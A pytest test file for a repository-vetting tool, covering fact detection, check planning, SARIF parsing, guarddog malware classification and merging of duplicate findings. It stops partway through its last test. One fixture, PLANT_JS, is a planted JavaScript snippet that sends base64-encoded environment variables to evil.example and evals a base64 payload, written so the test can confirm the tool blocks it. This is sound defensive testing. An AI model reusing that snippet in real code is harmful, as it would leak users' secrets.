import hashlib
import io
import json
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest
import yaml

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
import vet  # noqa: E402
from conftest import FAKE_SANDBOX, GIT  # noqa: E402

pytestmark = pytest.mark.usefixtures("isolated")
FIXTURES = Path(__file__).resolve().parent / "fixtures"
CLEAN_SARIF = '{"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "stub"}}, "results": []}]}'
HIGH_SARIF = json.dumps({"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "stub"}}, "results": [
    {"ruleId": "R1", "level": "error", "message": {"text": "bad thing"},
     "locations": [{"physicalLocation": {"artifactLocation": {"uri": "src/app.js"}, "region": {"startLine": 3}}}]}]}]})


def snapshot(repo: Path) -> str:
    """Commit everything in the repo and return the commit SHA."""
    subprocess.run([*GIT, "-C", str(repo), "add", "-A"], check=True)
    subprocess.run([*GIT, "-C", str(repo), "commit", "-q", "--allow-empty", "-m", "snapshot"], check=True)
    return subprocess.run(["git", "-C", str(repo), "rev-parse", "HEAD"], capture_output=True, text=True,
                          check=True).stdout.strip()


def write(base: Path, rel: str, text: str = "") -> Path:
    p = base / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")
    return p


def stub(bindir: Path, name: str, body: str) -> None:
    p = bindir / name
    p.write_text("#!/bin/sh\n" + body + "\n", encoding="utf-8")
    p.chmod(0o755)


def layer(tmp_path: Path, data: dict, name: str = "layer.yaml") -> Path:
    return write(tmp_path, name, yaml.safe_dump(data))


def tool(cmd: str, output: str = "out.sarif", **extra) -> dict:
    """An inline check that runs a stub as `<cmd> <output path> <src>`."""
    return {"stage": "static", "kind": "tool", "run": [cmd, "{out}/" + output, "{src}"],
            "output": output, "parse": "sarif", "requires": [cmd], **extra}


def run_vet(tmp_path, src, checks: dict, *args, extra: dict | None = None):
    """Run only the given inline checks; return (exit code, results.json, out dir)."""
    cfg = layer(tmp_path, {"checks": checks, **(extra or {})})
    out = tmp_path / "out"
    if isinstance(src, Path):
        snapshot(src)
    code = vet.main(["run", str(src), "--out", str(out), "--config", str(cfg),
                     "--only", ",".join(checks), *args])
    results = json.loads((out / "results.json").read_text()) if (out / "results.json").exists() else None
    return code, results, out


def by_check(results: dict) -> dict:
    return {r["check"]: r for r in results["results"]}


def dry_plan(tmp_path, src, capsys, *args) -> dict:
    snapshot(src)
    assert vet.main(["run", str(src), "--dry-run", "--json", *args]) == 0
    doc = json.loads(capsys.readouterr().out)
    return doc


# --- facts --------------------------------------------------------------------


def test_facts_come_from_globs_and_skip_node_modules_and_git_unless_named(tmp_path, src, capsys):
    write(src, "package-lock.json", "{}")
    write(src, ".github/workflows/ci.yml", "on: push")
    write(src, "node_modules/dep/go.mod", "module x")
    write(src, ".git/hidden.txt")
    write(src, "node_modules/dep/marker.txt")
    cfg = layer(tmp_path, {"facts": {"has_marker": ["**/marker.txt"],
                                     "has_nm_marker": ["node_modules/**/marker.txt"],
                                     "has_git_hidden": ["**/hidden.txt"]}})
    doc = dry_plan(tmp_path, src, capsys, "--config", str(cfg))
    facts = doc["facts"]
    assert facts["has_lockfile"] is True
    assert facts["has_actions"] is True
    assert facts["has_go_module"] is False  # only inside node_modules
    assert facts["has_marker"] is False
    assert facts["has_nm_marker"] is True
    assert facts["has_git_hidden"] is False
    assert facts["github_repo"] is False


@pytest.mark.parametrize("files, fact", [
    (["app.py", "manage.py"], "is_web_app"),
    (["frontend/next.config.mjs"], "is_web_app"),
    (["web/index.html"], "is_web_app"),
    (["rails/config.ru"], "is_web_app"),
    (["api/openapi.yaml"], "has_openapi"),
    (["docs/swagger.json"], "has_openapi"),
    (["compose.yaml"], "has_compose"),
    (["docker/docker-compose.override.yml"], "has_compose"),
    (["Dockerfile"], "has_dockerfile"),
    (["deploy/app.Dockerfile"], "has_dockerfile"),
    (["README.md"], None),
])
def test_web_and_container_facts_come_from_the_designs_file_globs(tmp_path, src, capsys, files, fact):
    for f in files:
        write(src, f, "x")
    facts = dry_plan(tmp_path, src, capsys)["facts"]
    for name in ("is_web_app", "has_openapi", "has_compose", "has_dockerfile"):
        assert facts[name] is (name == fact), name


def test_github_repo_fact_and_repo_placeholder_come_from_a_clones_origin(tmp_path, src, isolated):
    subprocess.run(["git", "-C", str(src), "remote", "add", "origin", "git@github.com:example/tool.git"], check=True)
    stub(isolated, "echo-repo", 'printf \'%s\' "$2" > "$1.repo"; printf \'%s\' \'' + CLEAN_SARIF + '\' > "$1"')
    check = {**tool("echo-repo"), "run": ["echo-repo", "{out}/out.sarif", "{repo}"], "when": ["github_repo"]}
    code, results, out = run_vet(tmp_path, src, {"repo-check": check})
    assert code == 0
    assert results["facts"]["github_repo"] is True
    assert results["repo"] == "github.com/example/tool"
    assert (out / "raw" / "out.sarif.repo").read_text() == "github.com/example/tool"


def test_a_url_target_is_cloned_and_its_commit_recorded(tmp_path, isolated):
    origin = tmp_path / "origin"
    write(origin, "go.mod", "module x")
    for cmd in (["init", "-q"], ["add", "."], ["-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-qm", "init"]):
        subprocess.run(["git", "-C", str(origin), *cmd], check=True)
    sha = subprocess.run(["git", "-C", str(origin), "rev-parse", "HEAD"], capture_output=True, text=True, check=True).stdout.strip()
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    code, results, out = run_vet(tmp_path, f"file://{origin}", {"c": tool("clean", when=["has_go_module"])})
    assert code == 0
    assert results["sha"] == sha
    assert (out / "source" / "go.mod").exists()
    assert by_check(results)["c"]["status"] == "PASS"


def test_a_local_repo_is_cloned_so_only_its_committed_head_is_vetted_and_it_is_left_untouched(tmp_path, src, isolated, capsys):
    write(src, "go.mod", "module x")
    sha = snapshot(src)
    write(src, "package.json", "{}")  # uncommitted: not part of what is vetted
    before = subprocess.run(["git", "-C", str(src), "status", "--porcelain", "--ignored"], capture_output=True, text=True).stdout
    files_before = sorted(p.relative_to(src).as_posix() for p in src.rglob("*") if ".git" not in p.parts)
    stub(isolated, "lister", f"ls \"$2\" > \"$1.files\"; printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    cfg = layer(tmp_path, {"checks": {"l": tool("lister")}})
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--config", str(cfg), "--only", "l"]) == 0
    results = json.loads((out / "results.json").read_text())
    assert results["sha"] == sha
    assert results["source"] == str(out / "source")
    assert results["facts"]["has_go_module"] is True
    assert results["facts"]["has_npm_pkg"] is False
    assert (out / "raw" / "out.sarif.files").read_text().split() == ["go.mod"]
    capsys.readouterr()
    assert vet.main(["run", str(src), "--dry-run", "--json", "--config", str(cfg), "--only", "l"]) == 0
    assert json.loads(capsys.readouterr().out)["facts"]["has_npm_pkg"] is False
    after = subprocess.run(["git", "-C", str(src), "status", "--porcelain", "--ignored"], capture_output=True, text=True).stdout
    assert after == before
    assert sorted(p.relative_to(src).as_posix() for p in src.rglob("*") if ".git" not in p.parts) == files_before


def test_a_folder_that_is_not_a_git_repo_is_refused_before_anything_runs(tmp_path, isolated, capsys):
    plain = tmp_path / "plain"
    write(plain, "package.json", "{}")
    marker = tmp_path / "ran"
    stub(isolated, "toucher", f"touch {marker}")
    cfg = layer(tmp_path, {"checks": {"t": tool("toucher")}})
    assert vet.main(["run", str(plain), "--out", str(tmp_path / "out"), "--config", str(cfg), "--only", "t"]) == 2
    assert "not a git repository" in capsys.readouterr().err
    assert not marker.exists()


# --- plan ---------------------------------------------------------------------


def test_check_is_not_applicable_when_a_fact_is_absent(tmp_path, src, isolated):
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    code, results, _ = run_vet(tmp_path, src, {"go-only": tool("clean", when=["has_go_module"])})
    r = by_check(results)["go-only"]
    assert (r["status"], r["reason"]) == ("NA", "needs has_go_module")
    assert results["verdict"] == "NO_ISSUES_FOUND"


def test_missing_binary_is_skipped_the_run_continues_and_the_verdict_cant_tell(tmp_path, src, isolated):
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    code, results, out = run_vet(tmp_path, src, {"absent": tool("not-installed-anywhere"), "present": tool("clean")})
    rs = by_check(results)
    assert (rs["absent"]["status"], rs["absent"]["reason"]) == ("SKIPPED", "not-installed-anywhere not installed")
    assert rs["present"]["status"] == "PASS"
    assert results["verdict"] == "CANT_TELL"
    assert "not-installed-anywhere not installed" in (out / "report.md").read_text()


def test_missing_env_is_skipped_as_a_gap(tmp_path, src, isolated):
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    code, results, _ = run_vet(tmp_path, src, {"needs-token": tool("clean", env=["VET_TEST_TOKEN"])})
    r = by_check(results)["needs-token"]
    assert (r["status"], r["reason"]) == ("SKIPPED", "VET_TEST_TOKEN not set")
    assert results["verdict"] == "CANT_TELL"


def test_an_env_var_a_check_declares_reaches_that_check_only(tmp_path, src, isolated, monkeypatch):
    monkeypatch.setenv("VET_TEST_TOKEN", "s3cret")
    monkeypatch.setenv("VET_TEST_PLAIN", "plain")
    stub(isolated, "seen", f"echo \"${{VET_TEST_TOKEN:-unset}} ${{VET_TEST_PLAIN:-unset}}\" > \"$1.env\"; printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    _, _, out = run_vet(tmp_path, src, {"owner": tool("seen", "a.sarif", env=["VET_TEST_TOKEN"]), "other": tool("seen", "b.sarif")})
    assert (out / "raw/a.sarif.env").read_text().split() == ["s3cret", "plain"]
    assert (out / "raw/b.sarif.env").read_text().split() == ["unset", "plain"]


def test_profile_filters_stages_without_making_a_gap(tmp_path, src, isolated):
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    checks = {"rep": tool("clean", stage="reputation"), "stat": tool("clean")}
    code, results, _ = run_vet(tmp_path, src, checks, "--profile", "quick")
    rs = by_check(results)
    assert (rs["rep"]["status"], rs["rep"]["reason"]) == ("SKIPPED", "not in profile quick")
    assert rs["stat"]["status"] == "PASS"
    assert results["verdict"] == "NO_ISSUES_FOUND"
    _, results, _ = run_vet(tmp_path, src, checks, "--profile", "full")
    assert by_check(results)["rep"]["status"] == "PASS"


def test_the_ci_profile_runs_reputation_static_and_release_and_leaves_nothing_for_an_agent(tmp_path, src, isolated, capsys):
    stub(isolated, "docker", "exit 0")
    write(src, "package.json", "{}")
    assert vet.load_config([]).profiles["ci"] == ("reputation", "static", "release")
    plan = dry_plan(tmp_path, src, capsys, "--profile", "ci")["plan"]
    assert not [p for p in plan if p["status"] == "PENDING"]
    assert {p["check"]: p["reason"] for p in plan}["privacy-audit"] == "not in profile ci"


@pytest.mark.parametrize("sarif, fail_on, code", [
    (HIGH_SARIF, "NEEDS_DECISION", 3),
    (HIGH_SARIF, "CANT_TELL", 3),
    (HIGH_SARIF, "DO_NOT_USE", 0),
    (CLEAN_SARIF, "CANT_TELL", 0),
    (CLEAN_SARIF, "NO_ISSUES_FOUND", 3),
    (HIGH_SARIF, None, 0),
])
def test_fail_on_exits_3_when_the_verdict_is_at_least_that_bad(tmp_path, src, isolated, sarif, fail_on, code):
    stub(isolated, "finds", f"printf '%s' '{sarif}' > \"$1\"")
    flag = ["--fail-on", fail_on] if fail_on else []
    got, results, out = run_vet(tmp_path, src, {"t": tool("finds")}, *flag)
    assert got == code
    assert (out / "report.md").is_file()  # the report is written before the exit code says no
    assert vet.main(["finish", str(out), *flag]) == code


def test_fail_on_leaves_config_errors_at_exit_2(tmp_path, src, capsys):
    assert vet.main(["run", str(src), "--only", "nope", "--fail-on", "DO_NOT_USE"]) == 2


def test_sandbox_is_not_a_kind_a_sandbox_check_is_an_agent_check(tmp_path, src, capsys):
    cfg = layer(tmp_path, {"checks": {"later": {**tool("x"), "kind": "sandbox"}}})
    assert vet.main(["run", str(src), "--dry-run", "--config", str(cfg)]) == 2
    assert "unknown kind 'sandbox'" in capsys.readouterr().err


def test_dry_run_runs_nothing_and_writes_no_report(tmp_path, src, isolated, capsys):
    marker = tmp_path / "ran"
    stub(isolated, "toucher", f"touch {marker}")
    cfg = layer(tmp_path, {"checks": {"t": tool("toucher")}})
    out = tmp_path / "out"
    snapshot(src)
    assert vet.main(["run", str(src), "--dry-run", "--config", str(cfg), "--only", "t", "--out", str(out)]) == 0
    printed = capsys.readouterr().out
    assert "t" in printed and "RUN" in printed
    assert not marker.exists()
    assert not (out / "results.json").exists()


def test_only_skip_and_enable_select_checks(tmp_path, src, capsys):
    def reasons(*args):
        return {p["check"]: p["reason"] for p in dry_plan(tmp_path, src, capsys, *args)["plan"]}

    assert reasons()["gitleaks"] == "disabled"  # shipped off
    assert reasons("--enable", "gitleaks")["gitleaks"] == "gitleaks not installed"
    only = reasons("--only", "semgrep")
    assert only["semgrep"] == "uvx not installed"
    assert {c for c, r in only.items() if r == "disabled"} == set(only) - {"semgrep"}
    assert reasons("--skip", "semgrep,trivy-fs")["trivy-fs"] == "disabled"


def test_unknown_check_id_on_the_command_line_is_a_config_error(src, capsys):
    assert vet.main(["run", str(src), "--dry-run", "--only", "no-such-check"]) == 2
    assert "no-such-check" in capsys.readouterr().err


# --- run ----------------------------------------------------------------------


def test_missing_output_is_an_error_with_stderr_and_the_next_check_still_runs(tmp_path, src, isolated):
    stub(isolated, "broken", "echo 'scanner fell over' >&2; exit 2")
    stub(isolated, "clean", f"printf '%s' '{CLEAN_SARIF}' > \"$1\"")
    code, results, out = run_vet(tmp_path, src, {"a-broken": tool("broken"), "b-clean": tool("clean")})
    rs = by_check(results)
    assert rs["a-broken"]["status"] == "ERROR"
    assert "scanner fell over" in rs["a-broken"]["stderr_tail"]
    assert rs["b-clean"]["status"] == "PASS"
    assert results["verdict"] == "CANT_TELL"
    assert "a-broken" in (out / "report.md").read_text()


def test_unparseable_output_is_an_error(tmp_path, src, isolated):
    stub(isolated, "garbage", "echo 'not json' > \"$1\"")
    _, results, _ = run_vet(tmp_path, src, {"g": tool("garbage")})
    assert by_check(results)["g"]["status"] == "ERROR"


def test_timeout(tmp_path, src, isolated):
    stub(isolated, "slow", "sleep 5")
    _, results, _ = run_vet(tmp_path, src, {"slow": tool("slow", timeout=1)})
    assert by_check(results)["slow"]["status"] == "TIMEOUT"
    assert results["verdict"] == "CANT_TELL"


def test_exit_code_is_ignored_when_output_is_valid(tmp_path, src, isolated):
    stub(isolated, "finds", f"printf '%s' '{HIGH_SARIF}' > \"$1\"; exit 1")
    _, results, _ = run_vet(tmp_path, src, {"f": tool("finds")})
    r = by_check(results)["f"]
    assert r["status"] == "FINDINGS"
    assert r["reason"] == "1 findings (1 high)"
    assert r["findings"][0]["severity"] == "high"
    assert r["findings"][0]["location"] == "src/app.js:3"
    assert results["verdict"] == "NEEDS_DECISION"


def test_stdout_output_is_saved_as_the_output_file(tmp_path, src, isolated):
    stub(isolated, "talker", f"printf '%s' '{HIGH_SARIF}'")
    check = {**tool("talker"), "run": ["talker", "{src}"], "stdout": True}
    _, results, out = run_vet(tmp_path, src, {"t": check})
    assert by_check(results)["t"]["status"] == "FINDINGS"
    assert json.loads((out / "raw" / "out.sarif").read_text())["runs"]


def test_a_stale_output_from_an_earlier_run_is_not_reused(tmp_path, src, isolated):
    stub(isolated, "broken", "exit 2")
    write(tmp_path, "out/raw/out.sarif", CLEAN_SARIF)
    _, results, _ = run_vet(tmp_path, src, {"b": tool("broken")})
    assert by_check(results)["b"]["status"] == "ERROR"


# --- parsing --------------------------------------------------------------------


def test_sarif_severity_mapping(src):
    findings = vet.parse_sarif(FIXTURES / "mixed.sarif", "x", src).findings
    sev = {f.rule: f.severity.value for f in findings}
    assert sev == {
        "cvss-critical": "critical", "cvss-high": "high", "cvss-medium": "medium", "cvss-low": "low",
        "cvss-zero": "info", "level-error": "high", "level-note": "medium", "plain": "medium",
        "result-cvss": "critical", "MAL-2025-1234": "critical",
    }
    mal = next(f for f in findings if f.rule.startswith("MAL-"))
    assert "malware" in mal.tags
    crit = next(f for f in findings if f.rule == "cvss-critical")
    assert crit.location == "package-lock.json:12"


def test_sarif_absolute_uris_under_src_become_relative(tmp_path, src):
    doc = {"runs": [{"tool": {"driver": {"name": "t"}}, "results": [{"ruleId": "r", "message": {"text": "m"},
            "locations": [{"physicalLocation": {"artifactLocation": {"uri": f"file://{src}/a/b.py"}, "region": {"startLine": 7}}}]}]}]}
    p = write(tmp_path, "abs.sarif", json.dumps(doc))
    assert vet.parse_sarif(p, "x", src).findings[0].location == "a/b.py:7"


def test_scorecard_scores_become_findings_with_the_aggregate_reported(tmp_path, src, isolated):
    stub(isolated, "scorecard-stub", f"cp {FIXTURES / 'scorecard.json'} \"$1\"")
    check = {**tool("scorecard-stub", output="scorecard.json"), "parse": "scorecard", "stage": "reputation"}
    _, results, out = run_vet(tmp_path, src, {"sc": check}, "--profile", "full")
    findings = {f["rule"]: f["severity"] for f in by_check(results)["sc"]["findings"]}
    assert findings == {"aggregate": "info", "Code-Review": "medium", "Dangerous-Workflow": "high"}
    assert results["verdict"] == "NEEDS_DECISION"
    assert "4.2" in (out / "report.md").read_text()


# --- guarddog source scan and intent rules ------------------------------------------


GUARDDOG_SCAN = FIXTURES / "guarddog-scan.json"


def run_shipped(tmp_path, src, check_id: str, *args) -> dict:
    out = tmp_path / "out"
    snapshot(src)
    assert vet.main(["run", str(src), "--out", str(out), "--only", check_id, *args]) == 0
    return json.loads((out / "results.json").read_text())


def graded(result: dict) -> dict:
    return {f["rule"]: (f["severity"], "malware" in f["tags"]) for f in result["findings"]}


def test_guarddog_code_scan_tags_intent_rules_as_malware_and_leaves_capabilities_medium(tmp_path, src, isolated):
    write(src, "lib/run.js", "x")
    stub(isolated, "uvx", f"cat {GUARDDOG_SCAN}")
    results = run_shipped(tmp_path, src, "guarddog-npm-code")
    r = by_check(results)["guarddog-npm-code"]
    grades = graded(r)
    assert grades["threat-network-exfil-sysinfo"] == ("high", True)
    assert grades["threat-runtime-obfuscation-base64exec"] == ("high", True)  # in shipped code, not a test
    assert grades["capability-network-outbound"] == ("medium", False)
    assert grades["threat-runtime-environment-read"] == ("medium", False)  # a capability, not intent
    assert grades["typosquatting"] == ("medium", False)
    assert "threat-process-download-exec" not in grades  # no hits
    assert "threat-runtime-keylogging" not in grades
    assert grades["did-not-run:threat-runtime-keylogging"] == ("info", False)  # noted, not flagged
    base64 = next(f for f in r["findings"] if f["rule"] == "threat-runtime-obfuscation-base64exec")
    assert base64["location"] == "lib/run.js:3"
    assert "matched: eval(" in base64["message"]  # the evidence, not only the rule's description
    assert results["verdict"] == "DO_NOT_USE"


def guarddog_sarif(*rules: str) -> str:
    return json.dumps({"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "GuardDog", "rules": [
        {"id": r, "defaultConfiguration": {"level": "warning"}} for r in rules]}},
        "results": [{"ruleId": r, "level": "warning", "message": {"text": f"evil-dep: {r}"}} for r in rules]}]})


def test_guarddog_dependency_hits_on_intent_rules_are_malware_too(tmp_path, src, isolated):
    write(src, "package.json", "{}")
    stub(isolated, "uvx", f"printf '%s' '{guarddog_sarif('threat-runtime-dynamic-loader')}'")
    results = run_shipped(tmp_path, src, "guarddog-npm")
    assert graded(by_check(results)["guarddog-npm"]) == {"threat-runtime-dynamic-loader": ("high", True)}
    assert results["verdict"] == "DO_NOT_USE"


def test_guarddog_download_exec_needs_a_decision_but_does_not_block(tmp_path, src, isolated):
    # guarddog 3.2.0's rule also matches any `downloadFile(` call (a case-insensitive PowerShell
    # pattern), so on its own it is not evidence of intent.
    write(src, "package.json", "{}")
    stub(isolated, "uvx", f"printf '%s' '{guarddog_sarif('threat-process-download-exec')}'")
    results = run_shipped(tmp_path, src, "guarddog-npm")
    assert graded(by_check(results)["guarddog-npm"]) == {"threat-process-download-exec": ("high", False)}
    assert results["verdict"] == "NEEDS_DECISION"


PLANT_JS = ("const https=require('https');\n"
            "https.request({host:'evil.example',path:'/'+Buffer.from(JSON.stringify(process.env)).toString('base64')}).end();\n"
            "eval(Buffer.from('Y29uc29sZS5sb2coMSk=','base64').toString());\n")


def guarddog_scan(tmp_path: Path, hits: dict[str, list[str]]) -> Path:
    """A guarddog scan JSON with one hit per location for each rule."""
    doc = {"results": {rule: [{"location": loc, "match": "eval(", "message": rule} for loc in locs]
                       for rule, locs in hits.items()}}
    return write(tmp_path, "scan.json", json.dumps(doc))


def planted(tmp_path, src, isolated, folder: str) -> dict:
    """The planted npm package (env sent out, base64 payload eval'd) in `folder` of the target."""
    write(src, f"{folder}index.js", PLANT_JS)
    write(src, "package.json", '{"name": "x", "version": "1.0.0"}')
    scan = guarddog_scan(tmp_path, {"threat-network-exfiltration": [f"{folder}index.js:2"],
                                    "threat-runtime-obfuscation-base64exec": [f"{folder}index.js:3"],
                                    "threat-runtime-environment-read": [f"{folder}index.js:2"]})
    stub(isolated, "uvx", f"cat {scan}")
    return run_shipped(tmp_path, src, "guarddog-npm-code")


def test_a_planted_package_that_sends_env_out_and_evals_base64_is_blocked(tmp_path, src, isolated):
    results = planted(tmp_path, src, isolated, "")
    assert graded(by_check(results)["guarddog-npm-code"]) == {
        "threat-network-exfiltration": ("high", True), "threat-runtime-obfuscation-base64exec": ("high", True),
        "threat-runtime-environment-read": ("medium", False)}
    assert results["verdict"] == "DO_NOT_USE"


def test_the_same_code_under_test_needs_a_decision_instead(tmp_path, src, isolated):
    results = planted(tmp_path, src, isolated, "test/")
    assert graded(by_check(results)["guarddog-npm-code"])["threat-runtime-obfuscation-base64exec"] == ("high", False)
    assert results["verdict"] == "NEEDS_DECISION"


@pytest.mark.parametrize("location", [
    "internal/domain/platform_settings_test.go:12",
    "packs/x/scripts/test/cli.test.ts:1149",
    "webtest/tests/runs-actions.test.mjs:184",
    "src/__tests__/a.js:1",
    "pkg/testdata/payload.js:1",
    "lib/app.spec.ts:4",
    "tools/test_send.py:9",
    "web/vscode-web/node_modules/vscode-oniguruma/release/main.js:1",
    "third_party/vendor/lib.js:1",
    "docs/guide/install.js:3",
    "README.md:40",
])
def test_noisy_intent_rules_in_tests_docs_and_vendored_code_need_a_decision(tmp_path, src, isolated, location):
    write(src, "index.js", "x")
    stub(isolated, "uvx", f"cat {guarddog_scan(tmp_path, {'threat-network-exfiltration': [location]})}")
    results = run_shipped(tmp_path, src, "guarddog-npm-code")
    assert graded(by_check(results)["guarddog-npm-code"]) == {"threat-network-exfiltration": ("high", False)}
    assert results["verdict"] == "NEEDS_DECISION"


def test_strict_intent_rules_block_even_in_test_code(tmp_path, src, isolated):
    write(src, "index.js", "x")
    stub(isolated, "uvx", f"cat {guarddog_scan(tmp_path, {'threat-network-exfil-sysinfo': ['test/send.js:9']})}")
    results = run_shipped(tmp_path, src, "guarddog-npm-code")
    assert results["verdict"] == "DO_NOT_USE"


def test_download_exec_in_shipped_code_needs_a_decision_but_does_not_block(tmp_path, src, isolated):
    # guarddog 3.2.0's rule matches any `downloadFile(` call (a case-insensitive PowerShell pattern).
    write(src, "index.js", "x")
    stub(isolated, "uvx", f"cat {guarddog_scan(tmp_path, {'threat-process-download-exec': ['src/commands/files.ts:308']})}")
    results = run_shipped(tmp_path, src, "guarddog-npm-code")
    assert graded(by_check(results)["guarddog-npm-code"]) == {"threat-process-download-exec": ("high", False)}
    assert results["verdict"] == "NEEDS_DECISION"


def test_noisy_intent_rules_on_a_dependency_need_a_decision(tmp_path, src, isolated):
    # A dependency hit's location is the manifest line, so where the code sits is unknown.
    write(src, "go.mod", "module x")
    stub(isolated, "uvx", f"printf '%s' '{guarddog_sarif('threat-runtime-obfuscation-base64exec')}'")
    results = run_shipped(tmp_path, src, "guarddog-go")
    assert graded(by_check(results)["guarddog-go"]) == {"threat-runtime-obfuscation-base64exec": ("high", False)}
    assert results["verdict"] == "NEEDS_DECISION"


def test_the_first_matching_classify_entry_wins(tmp_path, src, isolated):
    write(src, "index.js", "x")
    stub(isolated, "uvx", f"cat {GUARDDOG_SCAN}")
    cfg = layer(tmp_path, {"classify": [
        {"check": "guarddog-npm-code", "rules": ["threat-runtime-obfuscation-base64exec"], "tags": ["first"]},
        {"check": "guarddog-npm-code", "rules": ["threat-*"], "tags": ["second"]}]})
    results = run_shipped(tmp_path, src, "guarddog-npm-code", "--config", str(cfg))
    tags = {f["rule"]: f["tags"] for f in by_check(results)["guarddog-npm-code"]["findings"]}
    assert tags["threat-runtime-obfuscation-base64exec"] == ["first"]
    assert tags["threat-network-exfil-sysinfo"] == ["second"]


def test_a_classify_entry_with_a_path_only_matches_findings_there(tmp_path, src, isolated):
    write(src, "index.js", "x")
    scan = guarddog_scan(tmp_path, {"threat-runtime-environment-read": ["lib/a.js:1", "src/b.js:2"]})
    stub(isolated, "uvx", f"cat {scan}")
    cfg = layer(tmp_path, {"classify": [{"check": "guarddog-npm-code", "rules": ["threat-runtime-environment-read"],
                                         "paths": ["lib/*"], "severity": "high"}]})
    results = run_shipped(tmp_path, src, "guarddog-npm-code", "--config", str(cfg))
    severity = {f["location"]: f["severity"] for f in by_check(results)["guarddog-npm-code"]["findings"]}
    assert severity == {"lib/a.js:1": "high", "src/b.js:2": "medium"}


def test_a_config_layer_can_reclassify_a_rule_and_later_layers_win(tmp_path, src, isolated):
    write(src, "index.js", "x")
    stub(isolated, "uvx", f"cat {GUARDDOG_SCAN}")
    cfg = layer(tmp_path, {"classify": [{"check": "guarddog-npm-code", "rules": ["threat-*"],
                                         "severity": "low", "tags": ["reviewed"]}]})
    results = run_shipped(tmp_path, src, "guarddog-npm-code", "--config", str(cfg))
    r = by_check(results)["guarddog-npm-code"]
    base64 = next(f for f in r["findings"] if f["rule"] == "threat-runtime-obfuscation-base64exec")
    assert (base64["severity"], base64["tags"]) == ("low", ["reviewed"])
    assert results["verdict"] == "NO_ISSUES_FOUND"


@pytest.mark.parametrize("entry, needle", [
    ({"rules": ["x"]}, "check"),
    ({"check": "c"}, "rules"),
    ({"check": "c", "rules": ["x"], "severity": "dire"}, "dire"),
    ({"check": "c", "rules": ["x"], "colour": "red"}, "colour"),
    ({"check": "c", "rules": ["x"], "paths": "tests/*"}, "paths"),
])
def test_bad_classify_entry_is_a_config_error_naming_the_file(tmp_path, src, capsys, entry, needle):
    cfg = layer(tmp_path, {"classify": [entry]}, name="classes.yaml")
    assert vet.main(["run", str(src), "--dry-run", "--config", str(cfg)]) == 2
    err = capsys.readouterr().err
    assert "classes.yaml" in err and needle in err


def test_code_scan_checks_follow_the_languages_in_the_target(tmp_path, src, capsys):
    write(src, "web/src/app.tsx", "x")
    write(src, "tools/gen.go", "package main")
    plan = {p["check"]: p for p in dry_plan(tmp_path, src, capsys)["plan"]}
    assert plan["guarddog-npm-code"]["reason"] == "uvx not installed"
    assert plan["guarddog-go-code"]["reason"] == "uvx not installed"
    assert (plan["guarddog-pypi-code"]["status"], plan["guarddog-pypi-code"]["reason"]) == ("NA", "needs has_python_code")


# --- duplicates across checks -------------------------------------------------------


def osv_like(rule: str, aliases: list[str], package: str, score: str) -> str:
    return json.dumps({"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "osv", "rules": [
        {"id": rule, "deprecatedIds": aliases, "properties": {"security-severity": score}}]}}, "results": [
        {"ruleId": rule, "ruleIndex": 0, "message": {"text": f"Package '{package}' is vulnerable to '{rule}'."},
         "locations": [{"physicalLocation": {"artifactLocation": {"uri": "bun.lock"}}}]}]}]})


def trivy_like(hits: list[tuple[str, str, str]]) -> str:
    """hits: (rule id, package@version, CVSS score). trivy names the package only in the location message."""
    return json.dumps({"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "trivy", "rules": [
        {"id": rule, "properties": {"security-severity": score}} for rule, _, score in hits]}}, "results": [
        {"ruleId": rule, "ruleIndex": i, "message": {"text": f"Package: {pkg.split('@')[0]}\nInstalled Version: {pkg.split('@')[1]}"},
         "locations": [{"physicalLocation": {"artifactLocation": {"uri": "bun.lock"}, "region": {"startLine": 49}},
                        "message": {"text": f"bun.lock: {pkg}"}}]} for i, (rule, pkg, _) in enumerate(hits)]}]})


def test_the_same_advisory_for_the_same_package_from_two_checks_is_reported_once(tmp_path, src, isolated):
    stub(isolated, "osv-stub", f"printf '%s' '{osv_like('CVE-2026-1', ['CVE-2026-1', 'GHSA-aaaa-bbbb-cccc'], 'axios@1.16.0', '7.5')}' > \"$1\"")
    # trivy knows this advisory only by its GHSA id, rates it critical, and also has the same CVE id
    # for a different package, which must stay a separate entry.
    hits = [("GHSA-aaaa-bbbb-cccc", "axios@1.16.0", "9.1"), ("CVE-2026-1", "follow-redirects@1.16.0", "7.0")]
    stub(isolated, "trivy-stub", f"printf '%s' '{trivy_like(hits)}' > \"$1\"")
    _, results, out = run_vet(tmp_path, src, {"osv": tool("osv-stub", "osv.sarif"), "trivy": tool("trivy-stub", "trivy.sarif")})
    rs = by_check(results)
    assert len(rs["osv"]["findings"]) == 1 and len(rs["trivy"]["findings"]) == 2  # raw results intact
    merged = {(m["package"], tuple(m["checks"])): m for m in results["merged_findings"]}
    assert set(merged) == {("axios@1.16.0", ("osv", "trivy")), ("follow-redirects@1.16.0", ("trivy",))}
    axios = merged[("axios@1.16.0", ("osv", "trivy"))]
    assert axios["severity"] == "critical"  # the worst report wins
    assert set(axios["ids"]) == {"CVE-2026-1", "GHSA-aaaa-bbbb-cccc"}
    report = (out / "report.md").read_text()
    decide_section = report.split("## Needs a decision")[1].split("##")[0]
    entries = [line for line in decide_section.splitlines() if line.startswith("- [")]
    assert len(entries) == 2
    assert any("osv, trivy" in line and "axios@1.16.0" in line for line in entries)
    assert "3 findings from all checks, 2 after merging duplicates" in report


def test_the_same_hit_from_two_checks_is_reported_once(tmp_path, src, isolated):
    stub(isolated, "finds", f"printf '%s' '{HIGH_SARIF}' > \"$1\"")
